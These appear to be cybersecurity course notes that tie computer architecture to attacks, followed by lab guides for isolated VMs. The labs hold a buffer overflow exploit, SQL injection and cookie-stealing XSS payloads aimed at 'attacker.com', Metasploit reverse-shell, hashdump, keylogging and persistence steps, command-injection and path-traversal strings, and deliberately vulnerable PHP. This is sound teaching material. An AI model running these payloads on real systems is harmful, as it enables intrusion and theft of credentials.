# Computer Architecture — Cybersecurity Student Notes

### Based on: Von Neumann Architecture | Course: Computer Architecture

> **Audience:** Cybersecurity department students who are also software engineers.
> **Goal:** Understand computer architecture deeply _from an attacker and defender perspective_, with practical labs on personal systems, custom-built websites, and Metasploitable2 in VirtualBox/VMware.

---

## Table of Contents

1. [Von Neumann Architecture — Overview](#1-von-neumann-architecture--overview)
2. [Main Memory — Data & Instructions](#2-main-memory--data--instructions)
3. [CPU — Central Processing Unit](#3-cpu--central-processing-unit)
4. [ALU — Arithmetic Logic Unit](#4-alu--arithmetic-logic-unit)
5. [Registers — The Fastest Memory](#5-registers--the-fastest-memory)
6. [Control Unit](#6-control-unit)
7. [Bus Architecture — Address, Data, Control](#7-bus-architecture--address-data-control)
8. [Harvard vs Von Neumann — Security Implications](#8-harvard-vs-von-neumann--security-implications)
9. [Input/Output System](#9-inputoutput-system)
10. [Cybersecurity Attack Surface — Architecture Level](#10-cybersecurity-attack-surface--architecture-level)
11. [Practical Lab Guide](#11-practical-lab-guide)
12. [Attack Techniques by Hat Color](#12-attack-techniques-by-hat-color)
13. [Tools Every CyberSec Student Must Know](#13-tools-every-cybersec-student-must-know)
14. [Roadmap: What to Learn Next](#14-roadmap-what-to-learn-next)

---

## 1. Von Neumann Architecture — Overview

**Proposed by:** John von Neumann in **1945**
**Also called:** Stored Program Architecture / Stored Memory Architecture

### Core Concept

A single unified memory holds **both** the program (instructions) and the data. The CPU fetches instructions from memory, decodes them, executes them, and writes results back.

```
┌────────────────────────────────────────────────────┐
│                     COMPUTER                       │
│                                                    │
│  ┌──────────────┐        ┌────────────────────┐   │
│  │  INPUT       │──────▶ │       CPU           │   │
│  │  DEVICES     │        │  ┌─────────────┐   │   │
│  │  (keyboard,  │        │  │    ALU      │   │   │
│  │   mouse etc) │        │  └─────────────┘   │   │
│  └──────────────┘        │  ┌─────────────┐   │   │
│                           │  │  Registers  │   │   │
│  ┌──────────────┐        │  └─────────────┘   │   │
│  │  MAIN MEMORY │◀──────▶│  ┌─────────────┐   │   │
│  │  (Data +     │        │  │ Control Unit│   │   │
│  │  Instructions│        │  └─────────────┘   │   │
│  └──────────────┘        └────────────────────┘   │
│                                    │               │
│  ┌──────────────────────────────── ▼ ──────────┐  │
│  │           OUTPUT DEVICES (monitor, etc.)    │  │
│  └─────────────────────────────────────────────┘  │
└────────────────────────────────────────────────────┘
```

### Why This Matters for Security

> **The Von Neumann architecture's biggest weakness:** Because data and code share the same memory, an attacker who can write to memory can potentially **turn data into executable code**. This is the root cause of entire classes of attacks:
>
> - Buffer Overflow
> - Code Injection
> - Return-Oriented Programming (ROP)
> - Shellcode Injection

---

## 2. Main Memory — Data & Instructions

### What Is Main Memory?

Main memory (RAM — Random Access Memory) stores two things simultaneously:

| Type             | Example                                            |
| ---------------- | -------------------------------------------------- |
| **Data**         | Variables like `int A=10`, `B=20`, arrays, strings |
| **Instructions** | Machine code — MOV, ADD, SUB, JMP, CALL, RET       |

Each piece of data or instruction is stored at a specific **memory address**.

### Memory Layout of a Running Process

```
High Address ┌───────────────────┐
             │      Stack        │  ← Local variables, return addresses, function args
             │         ▼         │
             │    (grows down)   │
             │                   │
             │    (grows up)     │
             │         ▲         │
             │       Heap        │  ← Dynamically allocated memory (malloc, new)
             ├───────────────────┤
             │   BSS Segment     │  ← Uninitialized global/static variables
             ├───────────────────┤
             │   Data Segment    │  ← Initialized global/static variables
             ├───────────────────┤
             │   Text Segment    │  ← Program instructions (machine code)
Low Address  └───────────────────┘
```

### Security Relevance of Memory Sections

| Segment      | Attack Vector                                                |
| ------------ | ------------------------------------------------------------ |
| **Stack**    | Buffer overflow → overwrite return address → control EIP/RIP |
| **Heap**     | Heap overflow, use-after-free, heap spray                    |
| **Text**     | Code injection if not marked non-executable (NX/DEP bypass)  |
| **Data/BSS** | Format string attacks, global variable corruption            |

### Key Concepts

- **Virtual Memory:** Each process has its own isolated virtual address space. OS manages mapping to physical RAM.
- **Memory Pages:** Memory is divided into pages (typically 4KB). Each page has permissions: Read (R), Write (W), Execute (X).
- **NX Bit (No-Execute):** Hardware feature that marks certain memory regions as non-executable, preventing shellcode in the stack from running.

---

## 3. CPU — Central Processing Unit

### What Is the CPU?

The brain of the computer. It fetches instructions from memory, decodes them, and executes them. The CPU contains: ALU, Registers, and Control Unit.

### Fetch-Decode-Execute Cycle (Instruction Cycle)

```
  ┌──────────┐     ┌──────────┐     ┌──────────┐     ┌──────────┐
  │  FETCH   │────▶│  DECODE  │────▶│ EXECUTE  │────▶│ WRITE    │
  │          │     │          │     │          │     │ BACK     │
  │ Get instr│     │ Interpret│     │ ALU does │     │ Store    │
  │ from mem │     │ what it  │     │ the work │     │ result   │
  │ via PC   │     │ means    │     │          │     │          │
  └──────────┘     └──────────┘     └──────────┘     └──────────┘
        ▲                                                   │
        └───────────────────────────────────────────────────┘
                          (next instruction)
```

### CPU Security Vulnerabilities — The Big Ones

These are real-world hardware-level vulnerabilities that shook the entire industry:

#### Spectre (CVE-2017-5753, CVE-2017-5715)

- **What:** Exploits **speculative execution** — the CPU's optimization where it guesses which branch to run before the condition is evaluated.
- **Effect:** Leaks data from other processes, breaking process isolation.
- **Impact:** Affects nearly all modern CPUs (Intel, AMD, ARM).

#### Meltdown (CVE-2017-5754)

- **What:** Exploits **out-of-order execution**. Allows a user-space process to read kernel memory.
- **Effect:** An unprivileged process can read the entire kernel address space — passwords, keys, everything.
- **Fix:** Kernel Page Table Isolation (KPTI) — a software patch that slows down systems.

#### Rowhammer

- **What:** Repeatedly reading (hammering) specific DRAM rows causes bit flips in adjacent rows.
- **Effect:** Can flip bits in memory you don't have permission to access.
- **Exploit:** Can gain root privileges or escape VMs.

---

## 4. ALU — Arithmetic Logic Unit

### What Is the ALU?

A digital circuit inside the CPU that performs:

| Category       | Operations                                    |
| -------------- | --------------------------------------------- |
| **Arithmetic** | ADD, SUB, MUL, DIV                            |
| **Logical**    | AND, OR, XOR, NOT                             |
| **Shift**      | SHL (shift left), SHR (shift right), ROL, ROR |
| **Comparison** | CMP (sets flags)                              |

### Why ALU Matters in Security

**Bitwise operations are fundamental to cryptography and low-level exploits:**

```python
# XOR — the heart of many encryption schemes and obfuscation
# XOR with same key twice returns original value:
plaintext  = 0b10110101   # 181
key        = 0b11001100   # 204
ciphertext = plaintext ^ key   # 0b01111001 = 121
decrypted  = ciphertext ^ key  # 0b10110101 = 181 (original!)
```

**Shift Operations — used in:**

- Hash functions (MD5, SHA)
- Bitmasking for flag checks
- Fast multiplication/division by powers of 2

**Integer Overflow / Underflow — a common vulnerability:**

```c
// Vulnerable C code
uint8_t age = 255;
age = age + 1;   // Wraps to 0! Integer overflow
// If used in security checks, this breaks logic
```

**Arithmetic vulnerabilities to study:**

- Integer overflow leading to heap allocation of wrong size → heap overflow
- Signed/unsigned integer confusion
- Off-by-one errors in array indexing

---

## 5. Registers — The Fastest Memory

### What Are Registers?

Tiny, extremely fast storage built directly into the CPU chip. Store temporary data, addresses, and control information. Measured in bits: 8-bit, 16-bit, 32-bit, 64-bit.

### x86-64 General Purpose Registers

| Register      | 64-bit | 32-bit | 16-bit | Purpose                       |
| ------------- | ------ | ------ | ------ | ----------------------------- |
| Accumulator   | RAX    | EAX    | AX     | Return values, arithmetic     |
| Base          | RBX    | EBX    | BX     | General purpose, base pointer |
| Counter       | RCX    | ECX    | CX     | Loop counters                 |
| Data          | RDX    | EDX    | DX     | I/O, arithmetic               |
| Source Index  | RSI    | ESI    | SI     | Source for string ops         |
| Dest Index    | RDI    | EDI    | DI     | Destination for string ops    |
| Stack Pointer | RSP    | ESP    | SP     | **Top of stack**              |
| Base Pointer  | RBP    | EBP    | BP     | **Stack frame base**          |
| Instr Pointer | RIP    | EIP    | IP     | **Next instruction address**  |

> **R8–R15:** Additional 64-bit registers added in x86-64.

### Special Registers — Critical for Security

#### Instruction Pointer (RIP/EIP)

- Holds the address of the **next instruction to execute**.
- **If an attacker can control EIP/RIP, they control the program's execution flow.**
- Buffer overflow attacks aim to overwrite the saved return address on the stack, which eventually gets loaded into EIP when the function returns.

#### Stack Pointer (RSP/ESP)

- Points to the **top of the stack**.
- Every `PUSH` decrements RSP; every `POP` increments it.
- Corrupting RSP can crash a program or redirect execution.

#### Base Pointer (RBP/EBP)

- Points to the **base of the current stack frame**.
- Local variables are accessed relative to RBP.
- Buffer overflows can overwrite the saved RBP, allowing **frame pointer overwrite** attacks.

#### FLAGS Register

- Holds status bits after ALU operations:
  - **ZF** (Zero Flag): Set if result = 0
  - **SF** (Sign Flag): Set if result is negative
  - **CF** (Carry Flag): Unsigned overflow
  - **OF** (Overflow Flag): Signed overflow
- Conditional jumps (JZ, JNZ, JE, JNE) check these flags.
- Security: Manipulating conditions that set flags can bypass authentication checks.

### Stack Frame Layout (Critical for Buffer Overflow)

```
Higher addresses
┌─────────────────────┐
│   Function args     │  ← Passed by caller
├─────────────────────┤
│   Return Address    │  ← Where to go after function ends (SAVED EIP)
├─────────────────────┤
│   Saved EBP         │  ← Caller's base pointer
├─────────────────────┤
│   Local Variables   │  ← e.g., char buffer[64]
├─────────────────────┤  ← ESP (top of stack)
Lower addresses
```

**Buffer Overflow Attack Flow:**

```
1. Function has: char buf[64];
2. gets(buf);  // No bounds check! User inputs 100 bytes
3. Bytes 65-68 overwrite Saved EBP
4. Bytes 69-72 overwrite Return Address (Saved EIP)
5. When function returns, EIP = attacker-controlled address
6. Attacker points EIP at shellcode = arbitrary code execution!
```

---

## 6. Control Unit

### What Is the Control Unit?

The CU manages and coordinates all CPU activities. It does not execute instructions itself — it **directs** all other components.

### Two Key Signals

| Signal Type         | Purpose                                                                                |
| ------------------- | -------------------------------------------------------------------------------------- |
| **Timing Signals**  | Determines the order and timing of instruction execution (instruction pipeline stages) |
| **Control Signals** | Sends read/write commands to registers, memory, and ALU                                |

### Control Flow — Security Perspective

The control unit enforces the **normal flow** of a program. Attacks that subvert control flow are among the most powerful:

#### Control Flow Hijacking Attacks

**1. Return-Oriented Programming (ROP)**

- Modern systems have NX/DEP — the stack is non-executable, so you can't inject shellcode there.
- ROP chains: Instead of injecting code, attackers reuse existing code **already in memory**.
- A "gadget" is a small sequence of instructions ending in `RET`.
- By chaining gadgets together (each returns to the next), attacker constructs arbitrary logic without injecting a single byte of new code.

```
Normal: func() → return address → caller
ROP:    func() → gadget1 → gadget2 → gadget3 → ... → system("/bin/sh")
```

**2. Jump-Oriented Programming (JOP)**

- Similar to ROP but uses `JMP` instructions instead of `RET`.

**3. Call-Oriented Programming (COP)**

- Uses `CALL` instructions as dispatch gadgets.

#### Control Flow Integrity (CFI)

- **Defense mechanism:** Ensures the program only follows valid, pre-approved control flow paths.
- Implemented in compilers (clang's `-fsanitize=cfi`) and hardware (Intel CET — Control-flow Enforcement Technology).

---

## 7. Bus Architecture — Address, Data, Control

### What Is a Bus?

A communication pathway that connects CPU, memory, and I/O devices. Think of it as a highway with lanes.

### Three Types of Buses

```
CPU ─────────────────────────────── Memory / I/O
     ══════════ ADDRESS BUS ═══════▶   (unidirectional)
     ◀═════════  DATA BUS   ════════▶  (bidirectional)
     ══════════ CONTROL BUS ════════▶  (read/write signals)
```

| Bus             | Direction     | Purpose                                      | Width                                    |
| --------------- | ------------- | -------------------------------------------- | ---------------------------------------- |
| **Address Bus** | CPU → Memory  | Specifies which memory location to access    | 32-bit = 4GB addressable; 64-bit = 16 EB |
| **Data Bus**    | Bidirectional | Carries the actual data                      | 8, 16, 32, 64 bits                       |
| **Control Bus** | Both          | Carries read/write, clock, interrupt signals | Varies                                   |

### Bus Security Issues

**DMA (Direct Memory Access) Attacks:**

- DMA allows peripherals (GPU, NIC, etc.) to access memory directly without CPU involvement.
- **Thunderbolt/PCIe DMA Attack (also called "Evil Maid"):**
  - Plug a malicious Thunderbolt device into a locked but running laptop.
  - The device uses DMA to read/write memory directly, bypassing the OS and CPU protections.
  - Can extract BitLocker keys, credentials, or inject code.
  - **Tool used:** `PCILeech`, `MemProcFS`
  - **Defense:** IOMMU (Input-Output Memory Management Unit) — Intel VT-d, AMD-Vi

**PCI Bus Attacks:**

- Malicious PCIe cards can also perform DMA attacks.
- Rogue network cards have been used to sniff memory.

---

## 8. Harvard vs Von Neumann — Security Implications

| Feature       | Von Neumann                              | Harvard                                               |
| ------------- | ---------------------------------------- | ----------------------------------------------------- |
| Memory        | Single unified (data + instructions)     | Separate instruction memory & data memory             |
| Performance   | Simpler, slower (Von Neumann bottleneck) | Faster — parallel fetch                               |
| Used in       | General-purpose PCs, servers             | Microcontrollers (PIC, AVR), DSPs                     |
| Security Risk | Higher — data can become code            | Lower — harder to inject code into instruction memory |

### Von Neumann Bottleneck

The CPU and memory are connected by a single bus. The CPU is always faster than memory, creating a **bottleneck**. Registers and cache are introduced to mitigate this.

**Security angle:** Cache-based side-channel attacks exploit timing differences caused by this bottleneck:

- **Flush+Reload**
- **Prime+Probe**
- **Cache timing attacks** (used in breaking AES implementations)

---

## 9. Input/Output System

### I/O Devices

- **Input:** Keyboard, mouse, microphone, webcam, USB drives, network interface
- **Output:** Monitor, printer, speakers

### I/O Security — Massive Attack Surface

| Device                 | Attack                                                               |
| ---------------------- | -------------------------------------------------------------------- |
| **Keyboard**           | Keyloggers (software/hardware), acoustic side-channel attacks        |
| **USB**                | BadUSB, Rubber Ducky (HID attack), malicious firmware                |
| **Network Card (NIC)** | Packet sniffing, ARP poisoning, DMA attacks                          |
| **Monitor**            | Van Eck phreaking (electromagnetic eavesdropping on monitor signals) |
| **Webcam**             | RAT (Remote Access Trojan) activation without indicator light        |
| **Microphone**         | Acoustic cryptanalysis, remote mic activation                        |

#### BadUSB Attack

- USB firmware is reprogrammable.
- A malicious USB stick can identify itself as a **keyboard** (HID device).
- When plugged in, it automatically "types" commands at superhuman speed.
- **Tool:** Hak5 USB Rubber Ducky, Bash Bunny
- **Defense:** Disable USB ports in BIOS/UEFI, use USBGuard on Linux.

#### Hardware Keylogger

- A small device between keyboard and USB port.
- Logs every keystroke to internal storage.
- Completely invisible to OS-level security tools.

---

## 10. Cybersecurity Attack Surface — Architecture Level

### The Complete Attack Surface Map

```
┌─────────────────────────────────────────────────────────────────┐
│                    ATTACK SURFACE                               │
│                                                                 │
│  HARDWARE LEVEL        FIRMWARE LEVEL       SOFTWARE LEVEL      │
│  ┌──────────────┐     ┌──────────────┐     ┌──────────────┐    │
│  │ CPU bugs     │     │ BIOS/UEFI    │     │ OS kernel    │    │
│  │ (Spectre,    │     │ rootkits     │     │ drivers      │    │
│  │  Meltdown,   │     │              │     │ system calls │    │
│  │  Rowhammer)  │     │ Secure Boot  │     │              │    │
│  ├──────────────┤     │ bypass       │     ├──────────────┤    │
│  │ DMA attacks  │     │              │     │ User apps    │    │
│  │ (PCILeech)   │     │ IPMI/BMC     │     │ Buffer ovfl  │    │
│  ├──────────────┤     │ vulnerabili- │     │ SQLi, XSS    │    │
│  │ BadUSB       │     │ ties         │     │ RCE          │    │
│  │ HID attacks  │     └──────────────┘     └──────────────┘    │
│  └──────────────┘                                               │
└─────────────────────────────────────────────────────────────────┘
```

### Memory-Based Attacks Summary

| Attack                    | What It Exploits                             | Target                      |
| ------------------------- | -------------------------------------------- | --------------------------- |
| **Stack Buffer Overflow** | No bounds checking on stack buffer           | Control EIP/RIP → RCE       |
| **Heap Buffer Overflow**  | No bounds checking on heap buffer            | Corrupt heap metadata       |
| **Use-After-Free**        | Accessing freed memory                       | Code execution              |
| **Format String**         | Uncontrolled format string (`printf(input)`) | Read/write arbitrary memory |
| **Integer Overflow**      | Arithmetic wrap-around                       | Allocate wrong-sized buffer |
| **Double Free**           | Freeing same pointer twice                   | Corrupt heap allocator      |
| **ROP Chain**             | Chaining existing gadgets                    | Bypass NX/DEP               |

### Mitigations and How Attackers Bypass Them

| Mitigation                                          | What It Does                                                              | Bypass Technique                                           |
| --------------------------------------------------- | ------------------------------------------------------------------------- | ---------------------------------------------------------- |
| **ASLR** (Address Space Layout Randomization)       | Randomizes memory addresses at load time                                  | Info leak vulnerability → leak address → calculate offsets |
| **NX/DEP** (No-Execute / Data Execution Prevention) | Stack/heap memory non-executable                                          | ROP chains (code reuse, no injection needed)               |
| **Stack Canary**                                    | Places random value before return address; checked before function return | Leak the canary via format string or info disclosure       |
| **PIE** (Position Independent Executable)           | Randomizes base address of executable                                     | Info leak to defeat ASLR                                   |
| **RELRO**                                           | Makes GOT (Global Offset Table) read-only                                 | Combined with other techniques                             |
| **SafeStack**                                       | Separates safe and unsafe stacks                                          | Complex information leak                                   |

---

## 11. Practical Lab Guide

### Lab Environment Setup

#### Required VMs

```
Host Machine
├── Kali Linux VM (Attacker)
│   ├── All offensive tools pre-installed
│   └── Your testing machine
├── Metasploitable2 VM (Victim - Linux)
│   ├── Deliberately vulnerable
│   └── IP: 192.168.x.x (host-only network)
├── Windows VM (Victim - Optional)
│   └── For Windows-specific attacks
└── Your Own Web Servers (Victim - Websites you built)
    └── LAMP/MEAN stack with intentional vulnerabilities for testing
```

#### Recommended Network Setup

- Use **Host-Only** or **Internal Network** adapter in VirtualBox/VMware
- Never expose Metasploitable2 to the internet
- Recommended subnet: `192.168.100.0/24`

---

### Lab 1: Understanding Memory with GDB

**Goal:** See registers, stack, and memory layout in a real running program.

```bash
# Install GDB and PEDA (Python Exploit Development Assistance for GDB)
sudo apt update && sudo apt install gdb -y
git clone https://github.com/longld/peda.git ~/peda
echo "source ~/peda/peda.py" >> ~/.gdbinit

# Create a simple C program
cat > /tmp/hello.c << 'EOF'
#include <stdio.h>
void secret() {
    printf("You found the secret function!\n");
}
void normal(char *input) {
    char buf[32];
    strcpy(buf, input);   // VULNERABLE: no bounds check
    printf("Hello, %s\n", buf);
}
int main() {
    normal("world");
    return 0;
}
EOF

# Compile without protections (for learning)
gcc -o /tmp/hello /tmp/hello.c -fno-stack-protector -z execstack -no-pie

# Debug it
gdb /tmp/hello
```

```gdb
# Inside GDB (with PEDA):
run                    # Run the program
disassemble main       # See assembly of main()
disassemble normal     # See assembly of normal()
break normal           # Set breakpoint at function
run
info registers         # See all register values!
x/20x $esp             # Examine 20 hex values at stack pointer
x/s $esp               # Examine string at address
ni                     # Next instruction
si                     # Step into
```

**What to observe:**

- Watch RSP/ESP move as you step through `PUSH` and `POP` instructions
- See how function arguments are placed on the stack
- Watch the return address get saved on the stack
- See how `strcpy` writes past the buffer boundary

---

### Lab 2: Buffer Overflow — Stack (on your compiled program)

**Goal:** Overwrite the return address to redirect execution to `secret()`.

```bash
# Find the address of secret()
objdump -d /tmp/hello | grep secret
# Example output: 08048456 <secret>:

# Find how many bytes to reach return address
python3 -c "from pwn import *; cyclic(100)" > /tmp/pattern.txt
# OR manually:
python3 -c "print('A'*32 + 'B'*4 + 'C'*4 + 'D'*4)"

# Use gdb to find the offset
gdb /tmp/hello
run $(python3 -c "print('A'*36 + 'BBBB')")
# When it crashes, check what address it tried to return to
# EIP = 0x42424242 (BBBB) means 36 bytes before return address!

# Now craft the exploit
python3 -c "
import struct
padding = b'A' * 36
secret_addr = struct.pack('<I', 0x08048456)  # little-endian
payload = padding + secret_addr
print(payload.decode('latin1'))
" | /tmp/hello
```

**Install pwntools for proper exploit development:**

```bash
pip install pwntools
```

```python
# exploit.py
from pwn import *

binary = ELF('/tmp/hello')
secret_addr = binary.symbols['secret']

padding = b'A' * 36
payload = padding + p32(secret_addr)

p = process(['/tmp/hello', payload])
print(p.recvall())
```

---

### Lab 3: Web Application Attacks on Your Own Website

**Setup your test website (LAMP stack):**

```bash
# On a VM or local machine
sudo apt install apache2 mysql-server php php-mysql -y

# Create a vulnerable PHP app
sudo mkdir -p /var/www/html/vuln
```

```php
<!-- /var/www/html/vuln/login.php — INTENTIONALLY VULNERABLE -->
<?php
$host = 'localhost';
$db   = 'testdb';
$user = 'root';
$pass = 'password';
$conn = new mysqli($host, $user, $pass, $db);

// VULNERABLE TO SQL INJECTION
$username = $_POST['username'];
$password = $_POST['password'];
$query = "SELECT * FROM users WHERE username='$username' AND password='$password'";
$result = $conn->query($query);

// VULNERABLE TO XSS
echo "Welcome, " . $_GET['name'];
?>
```

**SQL Injection Test:**

```sql
-- Normal login: username=admin, password=secret
-- SQL Injection:
username: admin' --
password: anything

-- This makes the query: SELECT * FROM users WHERE username='admin' --' AND password='anything'
-- The -- comments out the password check!

-- More payloads:
' OR '1'='1
' OR 1=1 --
' UNION SELECT 1,username,password FROM users --
```

**Using SQLMap (automate SQL injection):**

```bash
sqlmap -u "http://localhost/vuln/login.php" --data="username=admin&password=test" --dbs
sqlmap -u "http://localhost/vuln/login.php" --data="username=admin&password=test" -D testdb --tables
sqlmap -u "http://localhost/vuln/login.php" --data="username=admin&password=test" -D testdb -T users --dump
```

**XSS Test:**

```html
<!-- In URL: http://localhost/vuln/login.php?name=<script>alert('XSS')</script> -->

<!-- Stored XSS in a comment field: -->
<script>
  document.location = 'http://attacker.com/steal?cookie=' + document.cookie
</script>

<!-- XSS to steal session cookies: -->
<script>
  var img = new Image()
  img.src = 'http://your-listener-ip:8080/steal?c=' + encodeURIComponent(document.cookie)
</script>
```

---

### Lab 4: Metasploitable2 Attacks

**Initial Reconnaissance:**

```bash
# Discover Metasploitable2 on network
nmap -sP 192.168.100.0/24

# Full port scan
nmap -sV -sC -A -p- 192.168.100.x -oN metasploitable2_scan.txt

# Typical open ports on Metasploitable2:
# 21  - FTP (vsftpd 2.3.4 - backdoored!)
# 22  - SSH
# 23  - Telnet
# 25  - SMTP
# 80  - HTTP (DVWA, Mutillidae)
# 445 - SMB (Samba)
# 3306 - MySQL
# 5432 - PostgreSQL
# 6667 - IRC (Unreal IRCd backdoor)
# 8180 - Apache Tomcat
```

**Attack 1: vsftpd 2.3.4 Backdoor**

```bash
# This is a famous backdoor — the source was compromised
# Sending ":)" in the username triggers a backdoor on port 6200
msfconsole

msf> use exploit/unix/ftp/vsftpd_234_backdoor
msf> set RHOSTS 192.168.100.x
msf> run
# You get a shell!
```

**Attack 2: Samba usermap_script (CVE-2007-2447)**

```bash
msfconsole

msf> use exploit/multi/samba/usermap_script
msf> set RHOSTS 192.168.100.x
msf> set PAYLOAD cmd/unix/reverse
msf> set LHOST your-kali-ip
msf> run
# Root shell!
```

**Attack 3: MySQL with Default Credentials**

```bash
# Metasploitable2 has MySQL with no root password
mysql -h 192.168.100.x -u root
# If connected:
show databases;
use dvwa;
show tables;
select * from users;
```

**Attack 4: DVWA (Damn Vulnerable Web App)**

```
# Access at: http://192.168.100.x/dvwa
# Default creds: admin/password
# Set security level to LOW first for learning

# Exercises:
# 1. SQL Injection
# 2. XSS (Reflected and Stored)
# 3. Command Injection: 127.0.0.1; whoami
# 4. File Inclusion: ?page=../../../../etc/passwd
# 5. File Upload (bypass image filter to upload PHP shell)
# 6. CSRF
# 7. Brute Force login
```

---

### Lab 5: Post-Exploitation & Privilege Escalation

```bash
# After getting a shell on Metasploitable2:

# 1. Upgrade to Meterpreter
msf> sessions -u 1

# 2. System information
meterpreter> sysinfo
meterpreter> getuid
meterpreter> ps

# 3. Look for privilege escalation
meterpreter> run post/multi/recon/local_exploit_suggester

# 4. Capture keystrokes (demonstrates hardware I/O attack concept)
meterpreter> keyscan_start
meterpreter> keyscan_dump

# 5. Dump password hashes
meterpreter> run post/linux/gather/hashdump

# 6. Persistence (educational)
meterpreter> run post/linux/manage/sshkey_persistence
```

---

### Lab 6: Register and Assembly Analysis (RE basics)

```bash
# Install radare2 and Ghidra for reverse engineering

# radare2
sudo apt install radare2 -y
r2 /tmp/hello
> aaa          # analyze all
> afl          # list functions
> pdf @ main   # print disassembly of main
> pdf @ sym.normal
> VV           # visual mode graph

# Ghidra (Download from ghidra-sre.org)
# Ghidra decompiles binaries back to C-like pseudocode
# Excellent for analyzing malware or closed-source binaries
```

---

## 12. Attack Techniques by Hat Color

### White Hat (Ethical Hacking / Penetration Testing)

_Authorized testing to find and fix vulnerabilities._

| Technique                    | Description                                     | Tools                         |
| ---------------------------- | ----------------------------------------------- | ----------------------------- |
| **Vulnerability Assessment** | Scan for known CVEs, misconfigs                 | Nessus, OpenVAS, Nikto        |
| **Penetration Testing**      | Authorized end-to-end attack simulation         | Metasploit, Burp Suite        |
| **Code Review**              | Find vulnerabilities in source code             | Semgrep, Bandit, SonarQube    |
| **Fuzzing**                  | Send random/malformed input to find crashes     | AFL++, LibFuzzer, Boofuzz     |
| **Threat Modeling**          | Systematically identify threats before building | STRIDE, PASTA, DREAD          |
| **Red Teaming**              | Full-scope adversarial simulation               | Custom tooling, C2 frameworks |

### Gray Hat

_Hacking without explicit permission but without malicious intent — ethically and legally ambiguous._

| Technique                  | Description                                        | Note                                 |
| -------------------------- | -------------------------------------------------- | ------------------------------------ |
| **Bug Bounty Hunting**     | Find vulnerabilities in programs that authorize it | Fully legal within scope             |
| **Unauthorized Scanning**  | Scanning systems without permission                | Legally risky                        |
| **Responsible Disclosure** | Find a bug, report it privately to vendor          | Ethical gray area without prior auth |

### Black Hat (Understanding for Defensive Purposes)

_Malicious techniques you must understand to defend against._

> ⚠️ **IMPORTANT:** Study these to understand attacker mindset and build defenses. Only practice in your own labs, authorized environments, or within bug bounty program scope. Unauthorized hacking is illegal.

| Technique                | Architecture Relevance                      | How to Defend                          |
| ------------------------ | ------------------------------------------- | -------------------------------------- |
| **Shellcode injection**  | Von Neumann: data = code                    | NX/DEP, ASLR                           |
| **ROP chains**           | Control unit hijacking via return addresses | CFI, shadow stack                      |
| **Heap spray**           | Memory abuse for reliable exploitation      | ASLR, pointer authentication           |
| **Keylogger deployment** | I/O system attack                           | Endpoint security, behavioral analysis |
| **DMA attack**           | Bus architecture abuse                      | IOMMU, Thunderbolt security policies   |
| **Firmware rootkit**     | Below-OS persistence                        | Secure Boot, TPM, UEFI signing         |
| **Spectre/Meltdown PoC** | CPU speculation abuse                       | Microcode updates, OS patches          |
| **Side-channel attacks** | Cache/timing information leakage            | Constant-time algorithms               |

---

## 13. Tools Every CyberSec Student Must Know

### Reconnaissance

```
nmap          - Port scanning, service detection, OS fingerprinting
masscan       - Ultra-fast port scanner
shodan        - Search engine for internet-connected devices
theHarvester  - Email, domain, hostname harvesting
maltego       - Visual link analysis / OSINT
```

### Exploitation

```
Metasploit    - Exploitation framework (the standard)
pwntools      - Python library for exploit development
GDB + PEDA    - Debug and exploit binaries
ROPgadget     - Find ROP gadgets in binaries
pwndbg        - Enhanced GDB for exploit dev
```

### Web Application

```
Burp Suite    - The essential web proxy / scanner
sqlmap        - Automated SQL injection
nikto         - Web server scanner
gobuster      - Directory/file brute forcer
wfuzz         - Web fuzzer
hydra         - Login brute forcer
```

### Reverse Engineering

```
Ghidra        - NSA's free decompiler/disassembler
IDA Free      - Industry standard disassembler
radare2       - Open-source RE framework
Binary Ninja  - Modern RE tool (paid)
x64dbg        - Windows debugger
```

### Password Cracking

```
hashcat       - GPU-accelerated hash cracking
john          - John the Ripper (CPU-based)
rockyou.txt   - Famous wordlist (in Kali: /usr/share/wordlists/)
```

### Network

```
Wireshark     - Packet capture and analysis
tcpdump       - Command-line packet capture
ettercap      - MITM attacks
bettercap     - Modern MITM framework
scapy         - Packet crafting with Python
```

### Post-Exploitation

```
Meterpreter   - Advanced post-exploit shell
Empire        - PowerShell post-exploitation (Windows)
LinPEAS       - Linux privilege escalation suggester
WinPEAS       - Windows privilege escalation suggester
BloodHound    - Active Directory attack path analysis
```

---

## 14. Roadmap: What to Learn Next

### Phase 1: Foundations (Where You Are Now)

- [x] Computer Architecture (Von Neumann, CPU, Memory, Registers)
- [ ] Operating Systems (Process management, memory management, syscalls)
- [ ] Networking fundamentals (TCP/IP, OSI model, DNS, HTTP)
- [ ] Linux command line proficiency
- [ ] Basic programming in C and Python

### Phase 2: Core Security Concepts

- [ ] Cryptography (symmetric, asymmetric, hashing, PKI)
- [ ] Web security (OWASP Top 10 — SQLi, XSS, CSRF, IDOR, etc.)
- [ ] Network security (firewalls, IDS/IPS, VPN, TLS)
- [ ] Malware analysis basics (static and dynamic)
- [ ] Assembly language and low-level debugging

### Phase 3: Offensive Security

- [ ] Complete all DVWA modules on Metasploitable2
- [ ] TryHackMe / HackTheBox (structured CTF-style learning)
- [ ] Buffer overflow exploitation (32-bit then 64-bit)
- [ ] Web app penetration testing methodology
- [ ] Active Directory attacks (if pursuing enterprise security)

### Phase 4: Advanced

- [ ] Exploit development (bypassing all modern mitigations)
- [ ] Kernel exploitation
- [ ] Reverse engineering malware
- [ ] Fuzzing and vulnerability research
- [ ] Bug bounty hunting

### Certifications to Target

| Cert              | Level                 | Focus                        |
| ----------------- | --------------------- | ---------------------------- |
| CompTIA Security+ | Beginner              | Broad security concepts      |
| CEH               | Intermediate          | Ethical hacking methodology  |
| OSCP (OffSec)     | Intermediate-Advanced | Hands-on penetration testing |
| GXPN (GIAC)       | Advanced              | Exploit development          |
| OSED (OffSec)     | Advanced              | Windows exploit development  |

### Practice Platforms

- **TryHackMe** — guided learning paths, great for beginners
- **HackTheBox** — realistic boxes, competitive
- **PicoCTF** — beginner-friendly CTF
- **PortSwigger Web Security Academy** — best free web security training
- **pwn.college** — binary exploitation deep dive (free, university-grade)
- **VulnHub** — downloadable VMs like Metasploitable2

---

## Quick Reference: Architecture → Attack Mapping

| Architecture Concept          | Attack That Exploits It              | Defense                                |
| ----------------------------- | ------------------------------------ | -------------------------------------- |
| Unified memory (Von Neumann)  | Code injection, shellcode            | NX/DEP, W^X policy                     |
| Stack (registers + memory)    | Buffer overflow, ROP                 | Stack canary, ASLR, CFI                |
| Fetch-Decode-Execute cycle    | Spectre (speculative execution leak) | CPU microcode patches, KPTI            |
| Instruction Pointer (EIP/RIP) | Control flow hijacking               | CFI, shadow stack (Intel CET)          |
